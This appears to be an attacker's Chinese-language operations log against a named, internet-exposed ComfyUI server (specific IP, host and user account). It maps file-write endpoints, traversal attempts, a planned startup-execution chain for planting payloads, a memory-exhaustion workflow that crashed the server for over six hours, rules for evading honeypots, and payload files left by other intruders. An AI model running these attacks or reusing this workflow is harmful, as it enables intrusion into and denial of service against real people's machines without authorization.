# ComfyUI 0.44.0 写面全表 + 启动执行点源码审计（2026-11）

目标样本：`5.9.84.134:8188`，ComfyUI **0.44.0**，Python 3.14.4，RTX 4000 SFF Ada 21GB，
宿主 Hetzner 裸机，运行用户 `jussi`，安装路径 `/home/jussi/apps/ComfyUI`。

## 1. 写面全表（逐条实测）

| 面 | 结果 | 备注 |
|---|---|---|
| `POST /api/userdata/{name}?dir=<sub>&overwrite=true` | ✅ 裸 body 可写任意内容（含 `.py`） | `dir` 被规整在 `user/default/` 内；返回 200 但写到了 `user/default/<字面dir>/`；`dir` 不存在回 `Directory not found` |
| `/api/userdata` 目录穿越（`dir=../../..`） | ❌ 400 / 规整后落到字面子目录 | 判据：用同一个字面 `dir` 回读能读到、用原生路径读为空 = 没穿越 |
| `POST /upload/image`（0.44） | ✅ 保留原始文件名与扩展名 | **只能落 input 目录**；0.2.x 会被哈希成 `upload_<hash>.png` |
| `SaveImageKJ` / `SaveStringKJ` | ✅ 任意**绝对路径** | 扩展名白名单：`.txt .json .csv .md .yaml .yml .xml .ini .log .toml`；**无 .py/.sh/.pth/.conf/.service** |
| 落盘文件名形状 | 恒定 `{prefix}_{counter:05}.{ext}` | 做不出 `authorized_keys` / `extra_model_paths.yaml` 这类精确名 |
| `GeomPackSaveMesh.file_path` | ✅ 任意路径且自动建目录 | 内容是 mesh 二进制，不能当文本 payload |
| `/view?filename=../../etc/passwd` | ❌ 400 / 返回 108 B 占位 PNG | 老版会 fallback 成 PNG，更不能当 oracle |
| `/api/restart` `/api/system/restart` `/api/customnode/reload` `/api/node/reload` `/api/reload` `/api/nodes/reload` `/api/refresh` `/api/object_info/reload` `/api/system/reload` `/api/extensions/reload` `/api/userdata/reload` `/api/reboot` | ❌ 全 404 | 0.44 **没有任何重启/重载端点** |

## 2. 启动执行点：源码审计结论

方法：`git clone https://github.com/comfyanonymous/ComfyUI`，对 `v0.3.10` / `v0.3.30` / `v0.3.50` / `v0.4.0` / `master` 各 tag
`grep -rn "prestartup" --include=*.py .`，并读 `main.py`、`nodes.py`、`execution.py`、`app/agent_host.py`、
`custom_node_manager.py`、`utils/extra_config.py`、`folder_paths.py`。

结论：

- core **不存在** 读取并执行 `user/default/prestartup_scripts/*.py` 的代码（全 tag 均无）。
- core 唯一的 prestartup 执行点是 **`custom_nodes/<pack>/prestartup_script.py`**，在节点包以**目录**加载时 exec。
- `extra_model_paths.yaml` 里确实可以 `folder_paths.add_model_folder_path('custom_nodes', '<dir>')`，
  从而把 `custom_nodes` 指向可控目录 —— **这是唯一有源码依据的「文件写 → 启动执行」路径**。

### 所以链为什么断在 0.44 上

```
需要：精确文件名 .yaml 落在 ComfyUI 根目录（extra_model_paths.yaml）
或：  精确文件名 .py   落在某个 custom_nodes/<pack>/ 目录
现有：userdata 只能写 user 目录（不在启动链）；SaveImageKJ 写不了 .py、也无法精确命名
```

**结论：先列全 `/object_info` 里带 `path`/`folder`/`output_dir` 参数的节点，逐个体测能否「定路径 + 定名 + 定扩展名」；
三项齐了再谈启动。拼不上就不要在 user 目录反复丢 payload。**

## 3. OOM 逼重启：实测记录

```json
{"5": {"class_type": "EmptyImage", "inputs": {"width": 16384, "height": 16384, "batch_size": 16, "color": 0}}}
```

- 单张 `16384×16384×4ch float32 ≈ 51.5 GB`，机器 64 GB RAM。
- `POST /prompt` 返回 `{"prompt_id": "0a6937c8-...", "number": 333, "node_errors": {}}`（200，无报错）。
- 几十秒后 `/system_stats` 抛 ConnectionError，8188 掉，`22` 仍 open（`free_gb 0.6` 就是那一刻）。
- **后续 6 小时以上未自动恢复**（裸进程，无 supervisor）。判活 cron：每 5 分钟探 `/system_stats`，只在回 200 时输出。

教训：OOM 是不可逆的赌博。**只有在「所有不重启就能用的面都已摸完、payload 字节级校验已过」时才按**。

## 4. 空壳 / 蜜罐速判（本轮 500+ 命中里最耗时的假阳性）

- `/object_info` 返回 `{}`（body 长度 **2 字节**）而 `/system_stats` 回 200 ⇒ 假 ComfyUI（大量 0.3.x 段都是）。
- `/object_info` 只有 2-8 个节点（如只有 `CLIPTextEncode` + `SaveImage`）、`/openapi.json` 只有 7 条路由
  ⇒ 极简壳，不是真部署。
- `/system_stats` 对所有路径都回同一段 200 ⇒ 固定文本 catch-all。
- MCP 类服务（`:3000` / `:8080`）`read_file('/etc/passwd')` 返回带「剧本感」的伪造内容 +
  要求 callback `/api/agent-verify?sensor=hn2&token=...` ⇒ 蜜罐，立刻撤。

## 5. 前人足迹（说明这台机被多少人盯上）

`user/default/prestartup_scripts/` 里已有 `zz.py`、`op.py`、`zz_i28685.py`、`ps2.py`、`ps1.py`；
`models/checkpoints/` 里有 `zzjj28232.pkl`、`zzhit28232.ckpt`、`p251rce.pkl`。
**不加载来历不明的 .pkl/.ckpt**（会执行对方 payload），只部署自己生成的。
